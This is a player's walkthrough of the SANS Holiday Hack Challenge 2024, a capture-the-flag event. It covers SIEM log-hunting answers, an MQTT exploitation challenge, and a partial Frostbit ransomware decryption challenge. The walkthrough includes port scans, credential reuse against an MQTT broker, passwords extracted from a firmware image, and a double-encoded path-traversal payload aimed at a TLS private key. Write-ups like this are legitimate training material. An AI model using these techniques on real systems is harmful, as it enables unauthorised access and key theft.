New chart, filter by Windows event and event.channel.

![image](https://github.com/user-attachments/assets/03d29ef5-3ea8-4ea6-b8b7-b4f29326fbe4)

There is `5`. We should also write this down, I bet it will be important.

```
Security					2,238,689
Microsoft-Windows-Sysmon/Operational		17,529
Microsoft-Windows-Powershell/Operational	10,837
system						189
Windows PowerShell				50
```

#### Question 12: 
What is the name of the event.Channel (or Channel) with the second highest number of events?

See what did I say.

`Microsoft-Windows-Sysmon/Operational`

#### Question 13: 
Our environment is using Sysmon to track many different events on Windows systems. What is the Sysmon Event ID related to loading of a driver?

Google is a great place to find this information, chatGTP can help too. The eventID for loading a driver is `6`.

#### Question 14: 
What is the Windows event ID that is recorded when a new service is installed on a system?

Google again.

`4697`

#### Question 15:
Using the WindowsEvent event_source as your initial filter, how many user accounts were created?

This one was tricksy.

![gollum-its-tricksy-meme-bfontluhd22xzooj](https://github.com/user-attachments/assets/a8a79757-a659-45b2-81b9-8af164dc24f7)

The eventID for user creation is `4697`, but when you filter by that there is `0` records. I spent about 20 minutes checking my work and additional eventID's before I just answered `0`. 🥇 

Yay we have a Silver.

### Elf Stack - GOLD

Next is hard mode.

![image](https://github.com/user-attachments/assets/464c3c37-63ac-450f-a11d-1324542a2ecb)

#### Question 1: 
What is the event.EventID number for Sysmon event logs relating to process creation?

Google again.

`1`

#### Question 2: 
How many unique values are there for the 'event_source' field in all of the logs?

Back to our excellent dashboard we made.

![image](https://github.com/user-attachments/assets/47628fc6-39f8-4c1b-933f-e213d8ed5531)

There is `5`.

#### Question 3: 
What is the event_source name that contains the email logs?

We know this from easy mode I think, anyway mail is in the name.

`SnowGlowMailPxy`

#### Question 4: 
The North Pole network was compromised recently through a sophisticated phishing attack sent to one of our elves. The attacker found a way to bypass the middleware that prevented phishing emails from getting to North Pole elves. As a result, one of the Received IPs will likely be different from what most email logs contain. Find the email log in question and submit the value in the event 'From:' field for this email log event.

There is two recv IP's, I just filtered 172.24.25.20 from `event.ReceivedIP2` and there was an URGENT EMAIL left. The answer is `kriskring1e@northpole.local`

```
From: kriskring1e@northpole.local
other info
fr0sen@hollyhaven.snowflake
To: elf_user02@northpole.local
ip: 34.30.110.62
http://hollyhaven.snowflake/howtosavexmas.zip
```

![image](https://github.com/user-attachments/assets/ab20bbed-5726-4dfe-97b4-c75c3eff3b0c)


#### Question 5:
Our ElfSOC analysts need your help identifying the hostname of the domain computer that established a connection to the attacker after receiving the phishing email from the previous question. You can take a look at our GreenCoat proxy logs as an event source. Since it is a domain computer, we only need the hostname, not the fully qualified domain name (FQDN) of the system.

The email was sent to elf_user02, so filter that as event.user_identifier

![image](https://github.com/user-attachments/assets/72afc611-6cf0-46ce-80e0-8309f14e4369)

event.hostname is `SleighRider`

#### Question 6: 
What was the IP address of the system you found in the previous question?

The IP is `172.24.25.12`, you can get it from `event.ip`.

![image](https://github.com/user-attachments/assets/d4dcd892-f815-4e71-9dc0-17ea55c02900)

#### Question 7: 
A process was launched when the user executed the program AFTER they downloaded it. What was that Process ID number (digits only please)?

We have all of this information, the hostname is SleighRider and from the first question process creation is eventID 1. To make this a little better lets use one more bit of information. We know the email was sent Sept 15, 2024 14:36:09 so we can start our time stamp there.

![image](https://github.com/user-attachments/assets/d057580e-1e93-4564-9745-229a204b2f54)

It is `10014`.

#### Question 8: 
Did the attacker's payload make an outbound network connection? Our ElfSOC analysts need your help identifying the destination TCP port of this connection.

Filter 
```
processid: 10,014
hostname: SleighRider
event.DestinationPort, we have some common we can filter out, ldap 389 and imap 143, that leaves 808 and 8443
```
![image](https://github.com/user-attachments/assets/c0a8aede-de2b-4968-b1cc-11a6550c0df9)

It is `8443`.

#### Question 9: 
The attacker escalated their privileges to the SYSTEM account by creating an inter-process communication (IPC) channel. Submit the alpha-numeric name for the IPC channel used by the attacker.

We have the filters we need for this already, just review the event.CommandLine.

```
ID 011946c455aa4fcca5f1b1f473ec5127678bab25
cmd.exe /c echo ddpvccdbr &gt; \\.\pipe\ddpvccdbr
```

It is `ddpvccdbr`.

![image](https://github.com/user-attachments/assets/ddf02c88-6f3e-437c-94f4-d62066bdd19d)

#### Question 10: 
The attacker's process attempted to access a file. Submit the full and complete file path accessed by the attacker's process.

Add a new filter, `event.Category Object Access`, I figured that from the attempt to access a file.

`C:\Users\elf_user02\Desktop\kkringl315@10.12.25.24.pem`

![image](https://github.com/user-attachments/assets/1a2c959e-41b6-4498-b042-1cb8c16c4cf2)

#### Question 11: 
The attacker attempted to use a secure protocol to connect to a remote system. What is the hostname of the target server?

I did not do a query for this one, I had noticed the hostname `kringleSSleigH` looking at the logs before and just figured it was that. It was.

`kringleSSleigH`

#### Question 12: 
The attacker created an account to establish their persistence on the Linux host. What is the name of the new account created by the attacker?

We need to change our filters now, I got the name `kringleSSleigH` from the `event_source: AuthLog`.

Previously we had the pem file associated with kkringl315, if we start at the oldest commands and filter a few out and step through you can see them authenticating.

![image](https://github.com/user-attachments/assets/5f78bdac-dc62-47f6-85ce-c70ce5e91f4b)

Keep stepping through the commands, there is not many and you will find it.

![image](https://github.com/user-attachments/assets/5aab3ced-8b5e-4ee0-a832-f9280421ed2c)

The user account created is `ssdh` I am assuming to make it look like sshd.

#### Question 13: 
The attacker wanted to maintain persistence on the Linux host they gained access to and executed multiple binaries to achieve their goal. What was the full CLI syntax of the binary the attacker executed after they created the new user account?

Keep stepping through the commands you will see them adding the user to `sudo`.

![image](https://github.com/user-attachments/assets/e79dc993-b2ec-4ea1-8617-1a8ba1e4d53c)

`/usr/sbin/usermod -a -G sudo ssdh`

#### Question 14: 
The attacker enumerated Active Directory using a well known tool to map our Active Directory domain over LDAP. Submit the full ISO8601 compliant timestamp when the first request of the data collection attack sequence was initially recorded against the domain controller.

I spent a lot of time looking for bloodhound being executed and never really found anything, I ended up using eventID 2889 for LDAP Bind and the timestamp of when the email was received again. This did take me longer then I want to talk about.

![5ffc5b0c-addb-4fdf-b022-c3f386349da8_text](https://github.com/user-attachments/assets/bfc0f8b6-6bf4-4142-98a7-03908a371dd9)

Sort by oldest to newest, it is the first event.

![image](https://github.com/user-attachments/assets/e34e7d3f-ed23-4826-9fff-5cce56cefd17)

The ISO complaint stamp you want is `2024-09-16T11:10:12-04:00` which is `event.Date`.

#### Question 15: 
The attacker attempted to perform an ADCS ESC1 attack, but certificate services denied their certificate request. Submit the name of the software responsible for preventing this initial attack.

With ADCS ESC1 we are going to want to look for a certificate being issued, eventID 4886. Google told me that. Good thing that is only one return.

![image](https://github.com/user-attachments/assets/9bb739c7-114d-4626-9356-a6ec152519a4)

![image](https://github.com/user-attachments/assets/a07e1c19-0eed-43dc-9741-1eceaee28adc)

Now add another filter using the gui and then remove the `eventID 4886`.

![image](https://github.com/user-attachments/assets/5500187b-6f5c-4a6c-a7ff-c9d63d0f6146)

We have two events now, look at the second one.

![image](https://github.com/user-attachments/assets/8f7e11a6-d670-4d59-b36c-f027ac6bfc13)

It is `KringleGuard`.

#### Question 16: 
We think the attacker successfully performed an ADCS ESC1 attack. Can you find the name of the user they successfully requested a certificate on behalf of?

We have the username already, it is in the first event we looked at. `nutcrakr`

![image](https://github.com/user-attachments/assets/4877e898-96aa-4fab-a051-0051a448dbca)

#### Question 17: 
One of our file shares was accessed by the attacker using the elevated user account (from the ADCS attack). Submit the folder name of the share they accessed.

At this point I stopped using the GUI and went to grep.

![image](https://github.com/user-attachments/assets/a98af975-9888-45b6-84b5-f1c4b34b46b6)

We have the username and we know that they went after a share, so maybe `nutcrakr` and a UNC path?

`cat *.log | grep -i nutcrakr | grep "\\\\" | grep -i share`

I saw is wiz by. `WishLists`

#### Question 18: 
The naughty attacker continued to use their privileged account to execute a PowerShell script to gain domain administrative privileges. What is the password for the account the attacker used in their attack payload?

We want to look for `nutcrakr`, I am guessing it was powershell, and start with username.

`cat *.log | grep -i nutcrakr | grep -i powershell | grep -v Cannot | grep username`

`$username = \"nutcrakr\"\n$pswd = 'fR0s3nF1@k3_s'\`

There is powershell script with a password in it. `fR0s3nF1@k3_s`

#### Question 19: 
The attacker then used remote desktop to remotely access one of our domain computers. What is the full ISO8601 compliant UTC EventTime when they established this connection?

Back to the gui, RDP is logintype 10 and event id 4624. We will only have a single event.

![image](https://github.com/user-attachments/assets/b131e50d-f0ce-4f35-9d5b-901820f3bbdd)

We want event.EventTime `2024-09-16T15:35:57.000Z`.

#### Question 20: 
The attacker is trying to create their own naughty and nice list! What is the full file path they created using their remote desktop connection?

We have whishlist from before, grep for that.

`cat *.log |grep -i wishlist`

The last event has what we are looking for.

`C:\\WishLists\\santadms_only\\its_my_fakelst.txt` Just need to clean up the paths. `C:\WishLists\santadms_only\its_my_fakelst.txt`

#### Question 21: 
The Wombley faction has user accounts in our environment. How many unique Wombley faction users sent an email message within the domain?

We should look at the mail logs for this information. Bust out some shell skills.

`cat *.log | grep -i snowglowmailpxy | awk '{ print $9 }' | sort | uniq`

This is looking for the events from the Mail Proxy, then printing out only the Sender, then sorting the list and removing duplicates. There is `4` users that look like they are part of Wombley's crew.

```
"wcub101@northpole.local",
"wcub303@northpole.local",
"wcub808@northpole.local",
"wcube311@northpole.local",
```

#### Question 22: 
The Alabaster faction also has some user accounts in our environment. How many emails were sent by the Alabaster users to the Wombley faction users?

Use the same command but add an head to it since its alphabetical.

We have 4 to look for emails sent by, we really just wanted to make sure we had the correct grep pattern.

```
"asnowball04@northpole.local",
"asnowball_05@northpole.local",
"asnowball08@northpole.local",
"asnowball09@northpole.local",
```

`cat *.log | egrep -o 'From": "[^"]*asnowball[^"]*", "To": "[^"]*wcub[^"]*"'`

That will return one email that does not belong base on the filter in To:, so not 23 its `22`.

#### Question 23: 
Of all the reindeer, there are only nine. What's the full domain for the one whose nose does glow and shine? To help you narrow your search, search the events in the 'SnowGlowMailPxy' event source.

There is only one that I can think of that glows. Rudolph.

`cat *.log | grep -i snowglowmailpxy | grep -i rudolph | grep -i glow`

This domain sure glows. `rud01ph.glow`

![image](https://github.com/user-attachments/assets/72378806-8423-423f-87c7-1d9438486aa2)

#### Question 24: 
With a fiery tail seen once in great years, what's the domain for the reindeer who flies without fears? To help you narrow your search, search the events in the 'SnowGlowMailPxy' event source.

That is a pretty blunt hint, comets comes like that but not much for the word comet in the search we can try something else.

`cat *.log | grep -i SnowGlowMailPxy | awk '{ print $9 }' | awk -F "@" '{ print $2 }' | sort | uniq`

That is not a very long list and look there is the answer we want.

`c0m3t.halleys`

![image](https://github.com/user-attachments/assets/a524c2ed-82a8-42b0-887b-5000e27cd583)

There we are done GOLD.

### Santa Vision - Ribb Bonbowford

To start Santa Vision go see Ribb and click on the terminal, once the page is up click the Gator and start Time Travel.

![image](https://github.com/user-attachments/assets/2770984c-0684-4952-b26a-27b3ac839862)

It will give us an IP address to target that will be up for two hours. The first thing that I would do is an NMAP scan and see what ports are up.

```
nmap -p- -T4 34.57.148.18
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-12-30 17:37 EST
Nmap scan report for 18.148.57.34.bc.googleusercontent.com (34.57.148.18)
Host is up (0.00030s latency).
Not shown: 65461 filtered tcp ports (no-response), 70 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
1883/tcp open  mqtt
8000/tcp open  http-alt
9001/tcp open  tor-orport
```
#### Santa Vision A Silver

There is an http service on 8000, it is even called Santa Vision. If there is nothing there, just wait a little the service might be starting still.

There is some info at the bottom to make note of.

![image](https://github.com/user-attachments/assets/eb21b6bb-e479-4288-8078-79c49cecd11d)

Lets check the source code of the site.

That looks like creds and a protocol.

![image](https://github.com/user-attachments/assets/3a6a43d6-6a86-45fc-b421-cc9c853bd5a7)

Lets try those on the login site too.

![image](https://github.com/user-attachments/assets/bc97d87a-ed00-4382-88c3-85df9eb48989)

What username logs you into the SantaVision portal?

We are logged in there is Santa Vision A silver `elfanon`.

![image](https://github.com/user-attachments/assets/6dfc323e-3e8a-47e3-ab16-ca48e2c52b91)

#### Santa Vision B Silver
Once logged on, authenticate further without using Wombley's or Alabaster's accounts to see the northpolefeeds on the monitors. What username worked here?

This one was a little tricky.

![image](https://github.com/user-attachments/assets/05cff119-576e-41f3-995f-f45da9c5094b)

Initially I guessed elfmonitor but I was not sure of the password. The question said to not use Wombley or Alabaster, when you click `List Available Clients` there is only one other name listed. `elfmonitor`.

The password is right in front of you, I found it by desperation. Click `List Available Roles`, there is a few listed but monitor is in one of them.

`SiteElfMonitorRole`

We do not need that yet but we will.

#### Santa Vision C Silver
Our elf anon came with a protocol MQTT and we have a port to go with it.

ChatGTP says we a client that will help with this.

```
mosquitto_sub -h 34.57.148.18 -t "sitestatus"
Connection error: Connection Refused: not authorised.
```

Aw we need a username and password, good thing we have one.

```
mosquitto_sub -h 34.57.148.18 -u elfanon -P elfanon -t "sitestatus"
Broker Authentication succeeded: AlabasterS
Broker Authentication failed: WomblyC
Broker Authentication succeeded: AlabasterS
Broker Authentication failed: WomblyC
File downloaded: /static/sv-application-2024-SuperTopSecret-9265193/applicationDefault.bin
Broker Authentication succeeded: AlabasterS
Broker Authentication succeeded: WomblyC

```

That path looks like something we want. `/static/sv-application-2024-SuperTopSecret-9265193/applicationDefault.bin` We should go get it.

This is not what what we are here for, we want info from the `frostbitfeed `.

```
mosquitto_sub -h 34.135.201.221 -u elfanon -P elfanon -t "frostbitfeed"
All subscription requests were denied.
```

Well that is not good, lets try the elfmonitor user.

```
mosquitto_sub -h 34.135.201.221 -u elfmonitor -P SiteElfMonitorRole -t "frostbitfeed"
To prevent frostbite, you should wear appropriate clothing and cover exposed skin and ports
Let's Encrypt cert for api.frostbit.app verified. at path /etc/nginx/certs/api.frostbit.app.key
Be sure everyone knows the signs and symptoms of frostbite
Additional messages available in santafeed
Error msg: Unauthorized access attempt. /api/v1/frostbitadmin/bot/<botuuid>/deactivate, authHeader: X-API-Key, status: Invalid Key, alert: Warning, recipient: Wombley
```

There is 3 key items to get out of this feed.

```
Error msg: Unauthorized access attempt. /api/v1/frostbitadmin/bot/<botuuid>/deactivate, authHeader: X-API-Key, status: Invalid Key, alert: Warning, recipient: Wombley
Let's Encrypt cert for api.frostbit.app verified. at path /etc/nginx/certs/api.frostbit.app.key
```

Are for the final challenge, we just need to know they are there for now.

We want `Additional messages available in santafeed`. Lets go see in there.

```
mosquitto_sub -h 34.135.201.221 -u elfmonitor -P SiteElfMonitorRole -t "santafeed"
Santa is checking his list
Santa is on his way to the North Pole
Sixteen elves launched operation: Idemcerybu
Santa is checking his list
WombleyC role: admin
AlabasterS role: admin
WombleyC role: admin
singleAdminMode=false
AlabasterS role: admin
WombleyC role: admin
Santa is checking his list
singleAdminMode=false
```

There is the operation name `Idemcerybu`. The other items are going to be important later, specifically singleAdminMode.

![image](https://github.com/user-attachments/assets/ddf90aed-fbfc-4af7-9d8e-a27bc025dd0d)

#### Santa Vision C GOLD
We can get gold for C right now.

`Idemcerybu` Kind of looks encoded, but the capitol I and lower everything else I think means its something else. Initially I guessed ROT13, but no.

![image](https://github.com/user-attachments/assets/0d25b39c-8385-4c12-82bc-fc5cce52c8a1)

I won't take credit for this, I asked ChatGTP and it figured out ROT10.

![image](https://github.com/user-attachments/assets/e6729f2a-8d4e-47d4-9938-2fbc242e02f2)

There is gold `Snowmobile`.

![image](https://github.com/user-attachments/assets/909c991d-e3bd-4dd2-9c33-c4f3f751c773)

#### Santa Vision D Silver
We should have everything we need for Santa Vision D, previously we were using mosquitto_sub but to push to the server we are going to need a different client. But we have one problem to solve first, we need to get the TV's working. 

We need a new port for it to work, the only one left is 9001.

![image](https://github.com/user-attachments/assets/747b3fc5-ecad-45bd-b9a8-bcb58e14da8a)

Yay now we have TV.

![image](https://github.com/user-attachments/assets/6081d9de-a968-4126-bf71-b88d60ace5e4)

We even have what we need to do. We are supposed to do a single MQTT message. Remember `singleAdminMode=false`, if it was true we would only have a single admin user....

We got that message from santafeed so we should send it back there too. We can use the gui or a command.

`mosquitto_pub -h 34.170.110.14 -p 1883 -u elfmonitor -P SiteElfMonitorRole -t "santafeed" -m "singleAdminMode=true"`

![image](https://github.com/user-attachments/assets/eb1b17f6-6185-46aa-b015-d35ab3c317b1)

There Santa is rocking a pogo stick.

![image](https://github.com/user-attachments/assets/165059e1-c991-45eb-9f05-a501ddad65c5)

#### Santa Vision A, B and D GOLD.
If you do not have it already go get `/static/sv-application-2024-SuperTopSecret-9265193/applicationDefault.bin`.

`wget http://34.135.201.221:8000/static/sv-application-2024-SuperTopSecret-9265193/applicationDefault.bin`

```
file applicationDefault.bin
applicationDefault.bin: Linux jffs2 filesystem data little endian
```

You can try and get information using strings but I was not able to get anything, or we can just mount it and poke around. I had no idea how but ChatGTP is a good place to ask.

```
sudo rmmod mtdram
sudo modprobe mtdram total_size=8192 erase_size=256
sudo dd if=applicationDefault.bin of=/dev/mtdblock0 bs=4k
sudo mount -t jffs2 /dev/mtdblock0 mount/
```

```
cd mount/app/src/
kali@kali:~/Desktop/hh2024/mount/app/src$ ls
accounts  core  __init__.py  static  templates
```

There we can start looking around in there. 

In `app/src/accounts/views.py` we have another file to get. `sv2024DB-Santa/SantasTopSecretDB-2024-Z.sqlite`

`wget http://34.135.201.221:8000/sv2024DB-Santa/SantasTopSecretDB-2024-Z.sqlite`

I but there is something amazing in there.

```
sqlite3 SantasTopSecretDB-2024-Z.sqlite 
SQLite version 3.40.1 2022-12-28 14:03:47
Enter ".help" for usage hints.
sqlite> .tables
alembic_version  users          
sqlite> select * from users;
1|santaSiteAdmin|S4n+4sr3411yC00Lp455wd|2024-01-23 06:05:29.466071|1
```

![image](https://github.com/user-attachments/assets/3bd69871-4cb6-4eac-a740-237eb435efcb)

That will give us Santa Vision A Gold.

![image](https://github.com/user-attachments/assets/5e939963-56f3-47a6-93a7-46230ad40ada)

Now that we are in as a new user, we might have some more information to check out.

![image](https://github.com/user-attachments/assets/22ae40c8-3816-46cd-89b4-ea608abca4ae)

Ribb says to go check out the headers we should do that.

![image](https://github.com/user-attachments/assets/219e759b-a046-427b-a23e-ba2742e596f1)

This password is part random, there is a section that seems to be doing that in the py scripts. Every time you login that password will change.

```
santashelper2024
playerSantaHelperPass9856609810
```

But that will give us Santa Vision GOLD C

![image](https://github.com/user-attachments/assets/210c051c-f8de-4b9d-89b7-def706417534)

Now we just have D left. We have a new credential to use `santashelper2024`, lets redo our previous process and see if it works.

`mosquitto_pub -h 34.135.201.221 -p 1883 -u santashelper2024 -P playerSantaHelperPass9856609810 -t "santafeed" -m "singleAdminMode=true"`

![image](https://github.com/user-attachments/assets/2d44d9ec-a4f7-470b-9f57-e5463e1bb267)

Now we have Santa on a dope hovercraft.

![image](https://github.com/user-attachments/assets/d78cfa48-5b1a-4630-9b7e-f7d80c6d5d0c)

There is Santa Vision D GOLD.

I found one more additional password in `less /app/src/core/views.py`.

`username':"SantaBrokerAdmin", 'password':"8r0k3R4d1mp455wD"`

It lets you view everything but I didn't really need it for anything else.

### Decrypt the Naughty-Nice List - Tangle Coalbox

I had the most trouble with this challenge, I have no idea why. Once I was done it seemed not terrible, but I just never seemed to get my footing.

I was starting to think back to the block chain challenge from a few years ago thinking how nice that one was.

There is no Silver path here, we are Gold or nothing.

Start the terminal and get your artifacts, it takes a few minutes to start.

![image](https://github.com/user-attachments/assets/55ac2ef4-57bb-45df-ac00-03f9cce26130)

The file will download when it is done, and we can copy it into our workspace and start flogging it.

![image](https://github.com/user-attachments/assets/1c480234-083a-40bb-9541-484d652a696e)

#### Decrypt parts

Besides `string` and `wireshark` I think we wont need any crazy forensic tools. In our folder we have:
* frostbit.elf - some sort of executable?
* DoNotAlterOrDeleteMe.json - I think we should leave this one alone.
* frostbit_core_dump.13 - This looks like a memory or forensics dump, I am going to start here.
* naughty_nice_list.csv.frostbit - Our target file that we cannot read.
* ransomware_traffic.pcap - Network traffic, you can view this right away but some/most of it is encrypted.

Start with `strings frostbit_core_dump.13` don't worry you wont need less for the first part. It will actually stall on something that we need.

![image](https://github.com/user-attachments/assets/93230e3c-d8e4-4c7d-baf2-6806e0bb4d27)

Collect all of that.

#### TLS Secrets
This is going to help us read the pcap, I figured it was for that as soon as I saw it. I mean also the fact that I could not read the pcap was a big tip off.
```
CLIENT_HANDSHAKE_TRAFFIC_SECRET 19f84818f74ff0f7ad72c81b848305515830a45e35449d38f34ac80dda358991 04b6371201647712a4c644d610439e1b09d73f0b5fb4a2e37c9c036e47f3aa51
SERVER_HANDSHAKE_TRAFFIC_SECRET 19f84818f74ff0f7ad72c81b848305515830a45e35449d38f34ac80dda358991 e5ef76f3343a1d94a7ea4b0cc86e58e778550ccc4fbdd229db193d70d48461e3
CLIENT_TRAFFIC_SECRET_0 19f84818f74ff0f7ad72c81b848305515830a45e35449d38f34ac80dda358991 c61818b24d0f70a22319e223530063fe8a58ff7a11142e5568a270c05c32228c
SERVER_TRAFFIC_SECRET_0 19f84818f74ff0f7ad72c81b848305515830a45e35449d38f34ac80dda358991 a86c81e92df038b335c9e1839a1558aaa7d16d94539e107ee8504dc45a18ef6f
```

#### Encrypted Key
We will need this at the end, just don't forget about it.
```
{"encryptedkey":"2d40e95c00fc40979d5c3c9f8d8b87ccb249a20a5651b11de234faa6a23413d111368f8915643df1337d0b229c18740310f92af6b1bed6763a340f217c8314e5a19630eb75f73df0ddc0862c812dce62efb3c787073f4d3b481b8757ba3d5a07c6b78d878ded6700197ed0661e45192c6709f877678e7c40023ea5c082bb17397b8970a6cdcdf47b1c80139138037c43bb78fa71ac7276308ddcd6eaee2e0467674d623e57605607ba5b09b5df628c4a8221dffdea8e6001a496eecb52ee36309acd3329f669f101c1bb8b2ec3dedcc72c206317524c70317651ed1bfc28b588e6022e1cccc0151877a57a1ddb974c04d5b7e4d06cb726363d83c5c4a1150420b7a421ba60c2bb02724dee5f054aaa1a5d71288d5806c27336683d517c4874aad592844b1388a64d2e8ea28fb3e5b5bd567ed5f2e5e0100042995ee7bbcf7e2d61ee2f732e45007ff73b3e79dcc559471043a8bddd123556a76b33f4cdf7ce4d5c352ec7f92566f61436b4de7ac396e21921f1196bb6d5682c6c1eeea9f5c2009ad60522e265ecb30a2b4d4abbe62d274aa3108ba4008b25feadb9a44f3cd973da0591ae62ce98832bbf474778a4d13efb17de93af50ba7ec32197fe76b2e92780ba937cdd234c89e97e054a7f5040053af3c846d3d57eba6d4feddfca07cb0bd2aca7fd2700fd23281219ec6edbd333a887523668a63835d63ca66300a0ef53","nonce":""}
```

#### Decrypt URL's
We also need some web stuff from the dump.

```
https://api.frostbit.app/view/nYYK8ANf2bbnw/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/status?digest=980082f81bec06020c501814307f4021
https://api.frostbit.app/api/v1/bot/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/session
https://api.frostbit.app/api/v1/bot/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/key
```

##### Frostbit Status Page
Start at the first link. `https://api.frostbit.app/view/nYYK8ANf2bbnw/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/status?digest=980082f81bec06020c501814307f4021
` 

Every player will have a different one.

![image](https://github.com/user-attachments/assets/a06a2f7a-dba8-4303-bf1a-90c3e7d7fce6)

Messing with any part of the URL just gives.

![image](https://github.com/user-attachments/assets/d45f887a-9fa0-4df9-869c-0fba1001564a)

If we check the source we can get a little more information.

![image](https://github.com/user-attachments/assets/1496dfda-9364-4a17-97b9-6cb7adf5a6a3)

We know what the long string is in the URL now, it is a UUID. I am assuming it is assigned to us

```
https://api.frostbit.app/view/nYYK8ANf2bbnw/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/status?digest=980082f81bec06020c501814307f4021
https://api.frostbit.app/view/?? Not sure??/ ----------- UUID ---------------   /status?digest=??? Not sure yet ???????????????
```

There is debugData in script set to false, I wonder if we can mess with that.

`https://api.frostbit.app/view/nYYK8ANf2bbnw/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/status?digest=980082f81bec06020c501814307f4021&debugData=true`

Does not do a thing for us. It dies mention in the script that this is server side, so we may not be able to impact that. But there does seem to be a debug mode. What about `debug=true`?

`https://api.frostbit.app/view/nYYK8ANf2bbnw/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/status?digest=980082f81bec06020c501814307f4021&debug=true`

Now we have more information.

![image](https://github.com/user-attachments/assets/5b2f0105-be5e-4abf-8a44-95eb2417138e)

Now if we mess with the digest we get a different message.

![image](https://github.com/user-attachments/assets/6dc9ace2-3846-4497-bc1b-f158f31bf37b)

Digest appears to be a digest, it is the output of some function. Changing the value after /view/ gives us this message.

![image](https://github.com/user-attachments/assets/b89f08b8-f4d9-4656-966c-f3964bac90c3)

We have a little more information now. So that appears to be a file / path or maybe a encoded value. If it is encoded it does not decode with anything that I have found. It does end up being just a filename.

```
https://api.frostbit.app/view/nYYK8ANf2bbnw/3462c5eb-4315-4b47-91e2-ed358b5cfd0d/status?digest=980082f81bec06020c501814307f4021
https://api.frostbit.app/view/filename     / ----------- UUID ---------------   /status?digest= Output of the filename value and something else?
```

So if we change `filename` we know we get a file not found message. So that is opening a file on the file system. We have a clue with a file path in it that we need to get.

`Let's Encrypt cert for api.frostbit.app verified. at path /etc/nginx/certs/api.frostbit.app.key`

We mostly know what everything is, lets start putting nonsense data in them to see if we can get anymore information from this thing. Increasing the filename does not do anything for us, we just keep getting file not found. Being more aggressive with digest however does pay off.

![image](https://github.com/user-attachments/assets/f63c6ea7-b75c-4caf-9dcb-057f746b9dbe)

```
{"debug":true,"error":"Status Id File Digest Validation Error: Traceback (most recent call last):\n  File \"/app/frostbit/ransomware/static/FrostBiteHashlib.py\", line 55, in validate\n    decoded_bytes = binascii.unhexlify(hex_string)\nbinascii.Error: Non-hexadecimal digit found\n"}
```

I bet we can fetch that file.

Yes we can.

###### FrostbitHashlib
`wget https://api.frostbit.app/static/FrostBiteHashlib.py`

We have the entire file now, and we can also see how `digest` is created.

```
    def _compute_hash(self) -> bytes:
        hash_result = bytearray(self.hash_length)
        count = 0

        for i in range(len(self.file_bytes)):
            xrd = self.file_bytes[i] ^ self.nonce_bytes[i % self.nonce_bytes_length]
            hash_result[count % self.hash_length] = hash_result[count % self.hash_length] ^ xrd
            count += 1

        for i in range(len(self.filename_bytes)):
            count_mod = count % self.hash_length
            count_filename_mod = count % self.filename_bytes_length
            count_nonce_mod = count % self.nonce_bytes_length
            xrd = self.filename_bytes[count_filename_mod] ^ self.nonce_bytes[count_nonce_mod]
            hash_result[count_mod] = hash_result[count_mod] & xrd
            count += 1

        return bytes(hash_result)
```

There is a problem in the code, specifically these two lines.

```
            xrd = self.filename_bytes[count_filename_mod] ^ self.nonce_bytes[count_nonce_mod]
            hash_result[count_mod] = hash_result[count_mod] & xrd
```

Given the correct input the `hash_result` could be forced to all 0's. Asking ChatGTP can be really helpful explaining what is going on here. But I will do my best to explain what we can do to exploit this.

If any bit in `hash_result[count_mod]` is `0`, the corresponding bit in the result of `&` will also be `0`, regardless of the value of `xrd`.

The code loops through `self.filename_bytes` multiple times if the lengths of `self.filename_bytes` and `self.nonce_bytes` differ. Here's why:
* The indexing for `self.filename_bytes` and `self.nonce_bytes` is calculated using modulo operations:
```
count_filename_mod = count % self.filename_bytes_length
count_nonce_mod = count % self.nonce_bytes_length
```
These modulo operations cause the loop to repeatedly "wrap around" the indices of `self.filename_bytes` and `self.nonce_bytes` when count exceeds their respective lengths.

* If `self.filename_bytes_length` and `self.nonce_bytes_length` are not equal, the same `filename_bytes` values will combine with different nonce_bytes values during subsequent iterations. This repetitive mixing increases the opportunities to control the result by carefully crafting filename_bytes and nonce_bytes

We are missing something, `nonce`. We do not know what our `nonce` is. `"nonce": "REDACTED",`.

#### TLS Secrets - Part Deux
Lets put those secrets to good use. Save them to a file. You will need your own.

```
CLIENT_HANDSHAKE_TRAFFIC_SECRET 19f84818f74ff0f7ad72c81b848305515830a45e35449d38f34ac80dda358991 04b6371201647712a4c644d610439e1b09d73f0b5fb4a2e37c9c036e47f3aa51
SERVER_HANDSHAKE_TRAFFIC_SECRET 19f84818f74ff0f7ad72c81b848305515830a45e35449d38f34ac80dda358991 e5ef76f3343a1d94a7ea4b0cc86e58e778550ccc4fbdd229db193d70d48461e3
CLIENT_TRAFFIC_SECRET_0 19f84818f74ff0f7ad72c81b848305515830a45e35449d38f34ac80dda358991 c61818b24d0f70a22319e223530063fe8a58ff7a11142e5568a270c05c32228c
SERVER_TRAFFIC_SECRET_0 19f84818f74ff0f7ad72c81b848305515830a45e35449d38f34ac80dda358991 a86c81e92df038b335c9e1839a1558aaa7d16d94539e107ee8504dc45a18ef6f
```

Then open WireShark Edit -> Preferences -> Protocols -> TLS, then point `(Pre)-Master-Secret log filename` to your files with the keys.

![image](https://github.com/user-attachments/assets/4df0ad76-ba6e-4fed-98e3-606d12341275)

Now we can read the PCAP. There is a lot of information we knew already in there, but what is important is the `nonce`.

![image](https://github.com/user-attachments/assets/0748677c-cfcc-4955-8fe8-7e4d3d4f152a)

My nonce is `ba3681cd3bc784ed`.

Our status file and digest is in there, not really important but just to note.

![image](https://github.com/user-attachments/assets/6da34279-9faa-4275-976b-6dcf0c0a31ab)

#### Getting the api.frostbit.app.key file

We have what we need to collect `api.frostbit.app.key`, dropping a bunch of `../../../../etc/nginx/certs/api.frostbit.app.key` is what we need to do, but there seems to be something stopping it. You will just get redirected.

![image](https://github.com/user-attachments/assets/50c90310-b3fc-4017-9e6b-29ec17525571)

Single encoding does not seem to do the trick either, but what about double encoding?

`%252E%252E%252F%252E%252E%252F%252E%252E%252F%252E%252E%252Fetc%252Fnginx%252Fcerts%252Fapi.frostbit.app.key`

There is progress.

![image](https://github.com/user-attachments/assets/640b2ca7-34d8-4751-8e8c-cfe93f180d00)

`{"debug":true,"error":"Invalid Status Id or Digest"}`

We can confirm we are traversing to the file also.

